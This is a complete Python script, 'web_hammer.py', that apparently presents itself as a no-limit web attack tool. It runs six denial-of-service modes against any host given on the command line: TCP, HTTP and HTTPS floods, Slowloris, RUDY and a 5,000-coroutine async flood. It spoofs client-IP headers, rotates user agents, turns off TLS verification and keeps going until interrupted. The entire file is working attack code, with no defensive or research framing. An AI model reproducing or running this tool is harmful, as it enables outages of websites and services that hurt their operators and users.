#!/usr/bin/env python3
# lang: Python 3.10+
# file: web_hammer.py
# dev: MUBIN BRO

import socket,ssl,threading,time,random,sys,os,asyncio
from collections import defaultdict

# ══════════════════════════════════════════════════════════════
#  CUSTOM BANNER — ADD YOUR BANNER HERE
# ══════════════════════════════════════════════════════════════

def banner():
    os.system('cls' if os.name=='nt' else 'clear')

    # ── তোর custom banner এখানে বসা ──
    custom = """

    [ 
                            ,*S@@@@@@@@@@@@@@@@@@S*,
                       :%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%:
                   ,?@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@?,
                .?#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#%.
              ;#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#;
            +#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#+
          :#@@@@@@@#?@@@@@@@@@@@#S%%%%%%%%%%%%S#@@@@@@@@@@@?#@@@@@@@#:
         S@@@@@#, ,#@@@@@@##%%S#S%S@S%#SS#%S@S%S#S%%#@@@@@@@#, ,#@@@@@S
       :#@@S;%.  ?@@@@@##%%#@#S%#@@#%@@SS@@%#@@#%S#@#%%##@@@@@?  .%;S@@#,
      *@@S :#. ,%S@@@#S%#S%%#%#@@@#%#@@SS@@#%#@@@#%#%%S#%S#@@@S%, .#: S@@*
     *@##  ?,;S:,#@@S%#@@@@S%#SS%%%%SS*+:;?S%%%%SS#%S@@@@#%S@@#,:S;,?  ##@*
    +@?:+  #+  ;#@#%#@@@@@#%@@@@@@%##  %S, :#%@@@@@@%#@@@@@#%#@#;  +#  +:?@+
   ,#% ++ ;  *#@@S%#@@@@@#%#@@@@@#%#@@#S%  %#%#@@@@@#%#@@@@@#%S@@#*  ; ++ %#,
   #@. ,?  S?:@@S%%S#@@@@%#@@@@@@SS@@@@%+#@@@SS@@@@@@#%@@@@#S%%S@@:?S  ?, .@#
  ;@#  .*%:  S@#%#@###S%%%S##@@@#%#@@@@SS@@@@#%#@@@##S%%%S###@#%#@S  :%*.  #@;
  S@S: .%  .@@#%#@@@@@@#%S@@@##SS%%%%%+  +%%%%%SS##@@@S%#@@@@@@#%#@@.  %. :S@S
 .@**# .. *%@@#S@@@@@@@#%#@@@@@@#%#@@@@SS@@@@#%#@@@@@@#%#@@@@@@@S#@@%* .. #**@.
 ;@,,#; .#?,@@S#@@@@@@@#%@@@@@@@#%@@##*??*##@@%#@@@@@@@%#@@@@@@@#S@@,?#. ;#,,@;
 *@; ,#,S; +@@%########S%########%+ S#*..*#S +%########%S########%@@+ ;S,#, ;@*
 *@#  ;#:  S@@%########S%###S?+:.  .##*,,*##.  .:+?S###%S########%@@S  :#;  #@*
 ;@S;  *. ?%@@S#@@@@@@@#%:         %@##::##@%         :%#@@@@@@@#S@@%? .*  ;S@;
 .@,S* ..,#:%@#S@@@@@@@#%          ?@@%  %@@?          %#@@@@@@@S#@%:#,.. *S,@.
  S* %#. +# .@#%#@@@@@@#*           #@?  ?@#           *#@@@@@@#%#@. #+ .#% *S
  ;@, .S*++  S@#%#@###S%.           :#*  *#:           .%S###@#%#@S  ++*S. ,@;
   #@:  .#;  S:#S%%S#@@#,             ;  ;             ,#@@#S%%S#:S  ;#.  :@#
   ,##%.  ?  %? SS%#@@@S                                S@@@#%S% ?%  ?  .%##,
    +#;%S; . +S  S#%#@@?                                ?@@#%#S  S+ . ;S%;#+
     *#, +#S+ S,  S@S%#+                                +#%S@S  ,S +S#+ ,#*
      *#?   ,+#S  :%,SS,                                ,SS,%:  S#+,   ?#*
       ,##S:    :, +? ..                                .. ?+ ,:    :S##,
         S@%%#%;    ;S                                    S;    ;%#%%@S
          :##;  :*?%S##S.                              .S##S%?*:  ;##:
            +#@#;.        .:*:                    :*:.        .;#@#+
              ;#@S*%#@@@#S*,                        ,*S#@@@#%*S@#;
                .?##+.                                    .+##?.
                   ,?@@@@@@@#.                    .#@@@@@@@?,
                       :%@@@#                      #@@@%:
                            .                      .

 ]

    """
    print(custom)

    sub="  ▓▒░  WEB HAMMER v8.0  ·  DEV BY MUBIN BRO  ·  NO LIMIT EDITION  ░▒▓"
    C=["\033[38;5;196m","\033[38;5;202m","\033[38;5;208m",
       "\033[38;5;214m","\033[38;5;220m","\033[38;5;118m",
       "\033[38;5;51m", "\033[38;5;93m", "\033[38;5;201m"]
    out=""
    for i,ch in enumerate(sub):
        out+=C[i%len(C)]+ch
    sys.stdout.write(out+"\033[0m\n\n")
    sys.stdout.flush()

# ══════════════════════════════════════════════════════════════
#  GLOBALS — NO LIMITS
# ══════════════════════════════════════════════════════════════

lock = threading.Lock()
cnt  = defaultdict(int)
# no stop_event — runs forever until Ctrl+C

UA=[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Android 14; Mobile; rv:125.0) Gecko/125.0 Firefox/125.0",
    "Mozilla/5.0 (Windows NT 10.0) Edge/124.0.2478.80",
    "curl/8.7.1","Wget/1.21.4","python-httpx/0.27.0","Go-http-client/2.0",
    "Googlebot/2.1","facebookexternalhit/1.1","Twitterbot/1.0",
    "Mozilla/5.0 (compatible; bingbot/2.0)","DuckDuckBot/1.0",
]

PATHS=[
    "/","/?"+("x=A"*300),"/api/v1/users","/api/v2/data",
    "/search?q="+("Z"*512),"/login","/admin",
    "/wp-login.php","/xmlrpc.php","/wp-admin/admin-ajax.php",
    "/"+"A"*2048,"/api/graphql","/oauth/token",
    "/.env","/.git/config","/config.php",
    "/api/v3/"+("x"*256),"/index.php?id="+str(random.randint(1,99999)),
]

def bump(k):
    with lock: cnt[k]+=1

def rip():
    return f"{random.randint(1,254)}.{random.randint(0,254)}.{random.randint(0,254)}.{random.randint(1,254)}"

def rua():   return random.choice(UA)
def rpath(): return random.choice(PATHS)

def mksock(t=2):
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1)
    s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,262144)
    s.setsockopt(socket.SOL_SOCKET,socket.SO_RCVBUF,262144)
    s.settimeout(t)
    return s

CTX=ssl.create_default_context()
CTX.check_hostname=False
CTX.verify_mode=ssl.CERT_NONE
CTX.set_ciphers("ALL:@SECLEVEL=0")

def hreq(host,method="GET",body=None):
    h=(f"{method} {rpath()} HTTP/1.1\r\n"
       f"Host: {host}\r\n"
       f"User-Agent: {rua()}\r\n"
       f"X-Forwarded-For: {rip()}\r\n"
       f"X-Real-IP: {rip()}\r\n"
       f"X-Originating-IP: {rip()}\r\n"
       f"X-Remote-IP: {rip()}\r\n"
       f"X-Remote-Addr: {rip()}\r\n"
       f"X-Client-IP: {rip()}\r\n"
       f"CF-Connecting-IP: {rip()}\r\n"
       f"True-Client-IP: {rip()}\r\n"
       f"Referer: https://{host}{rpath()}\r\n"
       f"Accept: text/html,application/xhtml+xml,*/*;q=0.8\r\n"
       f"Accept-Language: en-US,en;q=0.9,fr;q=0.8,de;q=0.7\r\n"
       f"Accept-Encoding: gzip, deflate, br, zstd\r\n"
       f"Cache-Control: no-cache, no-store, must-revalidate\r\n"
       f"Pragma: no-cache\r\n"
       f"DNT: 1\r\n"
       f"Connection: keep-alive\r\n")
    if body:
        h+=(f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body)}\r\n\r\n{body}")
    else:
        h+="\r\n"
    return h.encode()

# ══════════════════════════════════════════════════════════════
#  MODE 1 — TCP RAW  (infinite, no stop)
# ══════════════════════════════════════════════════════════════

def tcp_flood(host,port):
    p=os.urandom(65535)
    while True:
        try:
            s=mksock(1)
            s.connect((host,port))
            while True:
                s.sendall(p)
                bump("tcp")
        except:
            bump("err")

# ══════════════════════════════════════════════════════════════
#  MODE 2 — HTTP FLOOD (infinite)
# ══════════════════════════════════════════════════════════════

def http_flood(host,port=80):
    while True:
        try:
            s=mksock(3)
            s.connect((host,port))
            m=random.choice(["GET"]*3+["POST"]*2)
            b="&".join(f"f{i}={'X'*random.randint(200,2000)}"
                       for i in range(random.randint(30,80))) if m=="POST" else None
            r=hreq(host,m,b)
            while True:
                s.sendall(r)
                bump("http")
        except:
            bump("err")

# ══════════════════════════════════════════════════════════════
#  MODE 3 — HTTPS TLS BURN (infinite)
# ══════════════════════════════════════════════════════════════

def https_flood(host,port=443):
    while True:
        try:
            raw=mksock(3)
            raw.connect((host,port))
            s=CTX.wrap_socket(raw,server_hostname=host)
            m=random.choice(["GET","POST","PUT","PATCH"])
            b="data="+"Z"*random.randint(5000,16000) if m!="GET" else None
            r=hreq(host,m,b)
            while True:
                s.sendall(r)
                bump("https")
        except:
            bump("err")

# ══════════════════════════════════════════════════════════════
#  MODE 4 — SLOWLORIS (infinite, refill lost sockets)
# ══════════════════════════════════════════════════════════════

def slowloris(host,port,use_ssl=False):
    while True:
        socks=[]
        # fill phase
        while len(socks)<1000:
            try:
                s=mksock(10)
                s.connect((host,port))
                if use_ssl:
                    s=CTX.wrap_socket(s,server_hostname=host)
                s.sendall((f"GET {rpath()} HTTP/1.1\r\n"
                           f"Host: {host}\r\n"
                           f"User-Agent: {rua()}\r\n"
                           f"X-Forwarded-For: {rip()}\r\n"
                           f"Accept-Language: en-US\r\n").encode())
                socks.append(s)
            except:
                break
        # keep-alive drip phase
        while socks:
            alive=[]
            for s in socks:
                try:
                    s.send(f"X-a: {rip()}\r\n".encode())
                    alive.append(s)
                    bump("slow")
                except:
                    bump("err")
            socks=alive
            time.sleep(10)
        # all sockets dead — restart loop, refill

# ══════════════════════════════════════════════════════════════
#  MODE 5 — RUDY (infinite, restart on drop)
# ══════════════════════════════════════════════════════════════

def rudy(host,port,use_ssl=False):
    while True:
        try:
            s=mksock(90)
            s.connect((host,port))
            if use_ssl:
                s=CTX.wrap_socket(s,server_hostname=host)
            cl=random.randint(500_000_000,999_999_999)
            s.sendall((f"POST {rpath()} HTTP/1.1\r\n"
                       f"Host: {host}\r\n"
                       f"User-Agent: {rua()}\r\n"
                       f"X-Forwarded-For: {rip()}\r\n"
                       f"Content-Type: application/x-www-form-urlencoded\r\n"
                       f"Content-Length: {cl}\r\n\r\n").encode())
            while True:
                s.send(os.urandom(1))
                bump("rudy")
                time.sleep(20)
        except:
            bump("err")

# ══════════════════════════════════════════════════════════════
#  MODE 6 — ASYNC 5000 COROUTINES (infinite loop)
# ══════════════════════════════════════════════════════════════

async def _aworker(host,port,sem):
    async with sem:
        try:
            r,w=await asyncio.wait_for(
                asyncio.open_connection(
                    host,port,ssl=CTX if port==443 else False),
                timeout=3)
            m=random.choice(["GET","POST"])
            b=f"x={'A'*random.randint(1000,5000)}" if m=="POST" else None
            req=hreq(host,m,b)
            while True:
                w.write(req)
                await w.drain()
                bump("async")
        except:
            bump("err")

async def _aloop(host,port):
    sem=asyncio.Semaphore(5000)
    while True:
        await asyncio.gather(*[
            _aworker(host,port,sem) for _ in range(5000)
        ],return_exceptions=True)

def run_async(host,port):
    asyncio.run(_aloop(host,port))

# ══════════════════════════════════════════════════════════════
#  LIVE STATS — infinite, Ctrl+C to kill
# ══════════════════════════════════════════════════════════════

def stats():
    start=time.time()
    C=["\033[38;5;196m","\033[38;5;202m","\033[38;5;208m",
       "\033[38;5;214m","\033[38;5;220m","\033[38;5;118m",
       "\033[38;5;51m", "\033[38;5;93m", "\033[38;5;201m"]
    R="\033[0m"
    tick=0
    while True:
        time.sleep(1)
        tick+=1
        ela=max(int(time.time()-start),1)
        tot=sum(cnt[k] for k in ("tcp","http","https","slow","rudy","async"))
        pps=tot/ela
        blen=min(int(pps/300),28)
        bar=""
        for i in range(28):
            bar+=C[(tick+i)%len(C)]+("▓" if i<blen else "░")
        sys.stdout.write(
            f"\r{C[0]}TCP:{R}{cnt['tcp']:>8}"
            f" {C[1]}HTTP:{R}{cnt['http']:>8}"
            f" {C[2]}HTTPS:{R}{cnt['https']:>8}"
            f" {C[3]}SLOW:{R}{cnt['slow']:>7}"
            f" {C[4]}RUDY:{R}{cnt['rudy']:>6}"
            f" {C[5]}ASYNC:{R}{cnt['async']:>8}"
            f" \033[91mERR:{R}{cnt['err']:>5}"
            f" \033[93mPPS:{R}{pps:>7.0f}"
            f" [{bar}{R}]"
            f" \033[95m{ela}s{R}  "
        )
        sys.stdout.flush()

# ══════════════════════════════════════════════════════════════
#  LAUNCH — no duration, runs until Ctrl+C
# ══════════════════════════════════════════════════════════════

def launch(host,port,tpm):
    C=["\033[38;5;196m","\033[38;5;208m","\033[38;5;226m",
       "\033[38;5;118m","\033[38;5;51m", "\033[38;5;93m"]
    R="\033[0m"
    print(f"{C[0]}  [*] Target    :{R} {host}:{port}")
    print(f"{C[1]}  [*] Threads   :{R} {tpm}/mode")
    print(f"{C[2]}  [*] Duration  :{R} ∞ INFINITE — Ctrl+C to stop")
    print(f"{C[3]}  [*] Modes     :{R} TCP · HTTP · HTTPS · SLOWLORIS · RUDY · ASYNC")
    print(f"\033[91m  [!] FIRING — NO LIMIT\n{R}")

    pool=[]
    for _ in range(tpm):
        pool+=[
            threading.Thread(target=tcp_flood,  args=(host,port),daemon=True),
            threading.Thread(target=http_flood,  args=(host,port),daemon=True),
            threading.Thread(target=https_flood, args=(host,),    daemon=True),
        ]
    for _ in range(max(tpm//4,10)):
        pool+=[
            threading.Thread(target=slowloris,args=(host,port,False),daemon=True),
            threading.Thread(target=slowloris,args=(host,443, True), daemon=True),
            threading.Thread(target=rudy,     args=(host,port,False),daemon=True),
            threading.Thread(target=rudy,     args=(host,443, True), daemon=True),
        ]
    pool.append(threading.Thread(target=run_async,args=(host,443),daemon=True))
    pool.append(threading.Thread(target=stats,daemon=True))

    for t in pool: t.start()

    # block main thread forever
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        tot=sum(cnt[k] for k in ("tcp","http","https","slow","rudy","async"))
        print(f"\n\n\033[92m  [+] STOPPED  ·  Total: \033[97m{tot:,}\033[0m")
        for k in ("tcp","http","https","slow","rudy","async","err"):
            bar="▓"*min(cnt[k]//5000,25)
            print(f"\033[38;5;208m  {k.upper():<8} \033[93m{bar:<25} \033[97m{cnt[k]:,}\033[0m")
        print(f"\n\033[38;5;196m  ▓▒░  DEV BY MUBIN BRO  ·  WEB HAMMER v8.0  ░▒▓\033[0m\n")
        sys.exit(0)

# ══════════════════════════════════════════════════════════════
#  ENTRY
# ══════════════════════════════════════════════════════════════

if __name__=="__main__":
    banner()
    if len(sys.argv)<4:
        print("  Usage : python web_hammer.py <host> <port> <threads>")
        print("  Ex    : python web_hammer.py 192.168.1.1 80 500")
        print("  Stop  : Ctrl+C\n")
        sys.exit(1)
    launch(sys.argv[1],int(sys.argv[2]),int(sys.argv[3]))